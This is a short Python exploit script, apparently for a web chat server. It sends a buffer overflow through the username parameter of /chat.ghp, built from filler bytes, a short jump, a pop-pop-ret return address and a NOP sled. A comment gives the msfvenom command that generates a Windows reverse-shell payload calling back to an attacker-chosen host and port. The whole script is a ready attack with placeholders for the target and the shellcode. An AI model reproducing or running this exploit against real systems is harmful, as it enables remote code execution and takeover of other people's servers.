#!/usr/bin/python

import socket 

target_ip = 'iphere'
target_port = 80

exploit = '\x41' * 217 # A * 217
exploit += '\xEB\x06\x90\x90' # 8 byte jump.
exploit += '\xE5\x85\x01\x10' # pop r32, pop r32, retn instruction location
exploit += '\x90' * 16 # NOP SLED.

# msfvenom -p windows/shell_reverse_tcp LHOST=Ipaddr LPORT=4444 EXITFUNC=thread -f c -a x86 -b "\x00\x7e\x2b\x26\x3d\x25\x3a\x22\x0a\x0d\x20\x2f\x5c\x2e" -v shellcode
shellcode = "Shellcode here"



buffer = 'GET /chat.ghp?username=' + exploit + shellcode + '&password=test&room=1&sex=1 HTTP/1.1\r\n'
buffer += 'Host:iphere\r\n\r\n'  

s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect((target_ip,target_port))
s.send(buffer + '\r\n\r\n')
s.close()
